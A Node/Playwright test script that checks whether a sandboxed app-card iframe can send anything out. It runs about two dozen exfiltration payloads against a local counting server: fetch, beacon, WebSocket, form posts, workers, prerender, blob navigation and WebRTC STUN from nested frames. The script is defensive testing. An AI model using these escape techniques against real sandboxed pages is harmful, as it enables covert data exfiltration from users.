#!/usr/bin/env node
// Ways out of an app card's frame (threat C2), in a real browser. Each way runs alone in a frame built by the card's own document
// builder (lib/mcpApps/document.ts) with the card's sandbox (allow-scripts only), and every address it tries is a local server that
// counts arrivals: HTTP requests, TCP connections, and UDP packets (for WebRTC). A way that "reached" the server got out; one that
// did not is held. What no local server can count is named, not hidden.
// Usage: node_modules/.bin/tsx scripts/mcp-apps-lab/frameEscapeCheck.mjs
import { chromium } from 'playwright';
import http from 'node:http';
import dgram from 'node:dgram';
import { cardDocument } from '../../lib/mcpApps/document.ts';
import nextConfig from '../../next.config.mjs';

const arrivals = { http: [], tcp: 0, udp: 0 };
const server = http.createServer((req, res) => {
  if (req.url?.startsWith('/hit/')) arrivals.http.push(req.url);
  res.writeHead(200, { 'access-control-allow-origin': '*', 'content-type': 'text/plain' });
  res.end('ok');
});
server.on('connection', () => { arrivals.tcp += 1; });
server.on('upgrade', (req, socket) => { arrivals.http.push(req.url ?? ''); socket.destroy(); });
const port = await new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));
const udp = dgram.createSocket('udp4');
udp.on('message', () => { arrivals.udp += 1; });
await new Promise((resolve, reject) => udp.bind(port, '127.0.0.1', resolve).on('error', reject));
const HIT = `http://127.0.0.1:${port}`;
// The page that holds the card, sent with Codoptic's own page policy (next.config.mjs): its frame-src is what keeps a card's frame
// from moving to another address. A bare page without it would show ways out that the app does not have.
const pageHeaders = Object.fromEntries((await nextConfig.headers())[0].headers.map((header) => [header.key, header.value]));
const host = http.createServer((_req, res) => { res.writeHead(200, { ...pageHeaders, 'content-type': 'text/html' }); res.end('<!doctype html><body></body>'); });
const hostPort = await new Promise((resolve) => host.listen(0, '127.0.0.1', () => resolve(host.address().port)));

/** Each way: the card's own markup and script. All run at load, as an app's view does. */
const WAYS = [
  ['location (the frame moves)', `<script>location.href='${HIT}/hit/location'</script>`],
  ['link clicked', `<a id="a" href="${HIT}/hit/link" target="_blank">x</a><script>document.getElementById('a').click()</script>`],
  ['refresh added after load', `<script>var m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url=${HIT}/hit/meta';document.head.appendChild(m)</script>`],
  ['refresh in the markup', `<meta http-equiv="refresh" content="0;url=${HIT}/hit/metastatic">`],
  ['form submitted', `<form id="f" action="${HIT}/hit/form" method="post"><input name="x" value="1"></form><script>document.getElementById('f').submit()</script>`],
  ['window.open', `<script>window.open('${HIT}/hit/open','_blank')</script>`],
  ['fetch', `<script>fetch('${HIT}/hit/fetch').catch(function(){})</script>`],
  ['XMLHttpRequest', `<script>var x=new XMLHttpRequest();x.open('GET','${HIT}/hit/xhr');x.send()</script>`],
  ['beacon', `<script>navigator.sendBeacon('${HIT}/hit/beacon','x')</script>`],
  ['WebSocket', `<script>try{new WebSocket('ws://127.0.0.1:${port}/hit/ws')}catch(e){}</script>`],
  ['picture (img)', `<img src="${HIT}/hit/img">`],
  ['CSS url()', `<style>body{background:url('${HIT}/hit/css')}</style>`],
  ['nested frame', `<iframe src="${HIT}/hit/iframe"></iframe>`],
  ['prefetch link', `<link rel="prefetch" href="${HIT}/hit/prefetch">`],
  ['preconnect link', `<link rel="preconnect" href="${HIT}">`],
  ['prerender (speculation rules)', `<script type="speculationrules">{"prerender":[{"source":"list","urls":["${HIT}/hit/prerender"]}]}</script>`],
  ['blob page (navigates to a blob that calls out)', `<script>var u=URL.createObjectURL(new Blob(["<script>fetch('${HIT}/hit/blobpage')<\\/script>"],{type:'text/html'}));location.href=u</script>`],
  ['worker from a blob', `<script>try{new Worker(URL.createObjectURL(new Blob(["fetch('${HIT}/hit/worker')"],{type:'text/javascript'})))}catch(e){}</script>`],
  ['worker from an address', `<script>try{new Worker('${HIT}/hit/workerurl')}catch(e){}</script>`],
  ['service worker', `<script>if(navigator.serviceWorker){navigator.serviceWorker.register('${HIT}/hit/sw').catch(function(){})}</script>`],
  ['WebRTC (STUN packet)', `<script>try{var p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${port}'}]});p.createDataChannel('x');p.createOffer().then(function(o){return p.setLocalDescription(o)}).catch(function(){})}catch(e){}</script>`],
];
const STUN = (from) => `var p=new (${from}).RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${port}'}]});p.createDataChannel('x');p.createOffer().then(function(o){return p.setLocalDescription(o)}).catch(function(e){console.log('blocked '+e)})`;
WAYS.push(['WebRTC from an empty nested frame', `<iframe id="n"></iframe><script>setTimeout(function(){try{${STUN("document.getElementById('n').contentWindow")}}catch(e){console.log('blocked '+e)}},300)</script>`]);
WAYS.push(['WebRTC from a nested page written inline', `<script>var f=document.createElement('iframe');f.srcdoc="<script>"+${JSON.stringify(STUN('window'))}+"<\\/script>";document.body.appendChild(f)</script>`]);
WAYS.push(['WebRTC from a page built in memory', `<script>location.href=URL.createObjectURL(new Blob(["<script>"+${JSON.stringify(STUN('window'))}+"<\\/script>"],{type:'text/html'}))</script>`]);
/** Ways no local server can count; they are named in the report, not left out. */
const NOT_COUNTED = [{ way: 'dns prefetch of a public name', status: 'not counted', note: 'a name lookup: no packet reaches a local server for a public name; only the DNS resolver would see it' }];

const browser = await chromium.launch({ headless: true });
const out = [];
const only = process.env.ONLY ? process.env.ONLY.split(',') : null;
for (const [way, html] of WAYS.filter(([way]) => !only || only.some((name) => way.startsWith(name)))) {
  arrivals.http.length = 0; arrivals.tcp = 0; arrivals.udp = 0;
  const built = cardDocument(html, []);
  if (!built.ok) { out.push({ way, status: 'held', note: built.reason }); continue; }
  const page = await browser.newPage();
  const blocked = [];
  page.on('console', (msg) => { if (/Content Security Policy|Refused to|sandboxed|blocked/i.test(msg.text())) blocked.push(msg.text().slice(0, 120)); });
  await page.goto(`http://127.0.0.1:${hostPort}/`);
  await page.evaluate((srcdoc) => {
    window.__frameLoads = 0;
    const frame = document.createElement('iframe');
    frame.setAttribute('sandbox', 'allow-scripts');
    frame.addEventListener('load', () => { window.__frameLoads += 1; });
    frame.srcdoc = srcdoc;
    document.body.appendChild(frame);
  }, built.srcDoc);
  await page.waitForTimeout(2500);
  const frameLoads = await page.evaluate(() => window.__frameLoads);
  await page.close();
  const reached = arrivals.http.length + arrivals.tcp + arrivals.udp;
  // held: nothing arrived. open: something did. WebRTC is the known limit named in lib/mcpApps/csp.ts.
  const status = reached === 0 ? 'held' : 'open';
  out.push({ way, status, reached: { http: arrivals.http.length, tcp: arrivals.tcp, udp: arrivals.udp }, frameLoads, blocked: [...new Set(blocked)].slice(0, 2) });
}
await browser.close();
server.close();
host.close();
udp.close();
for (const line of out) console.log(JSON.stringify(line));
for (const item of NOT_COUNTED) console.log(JSON.stringify(item));
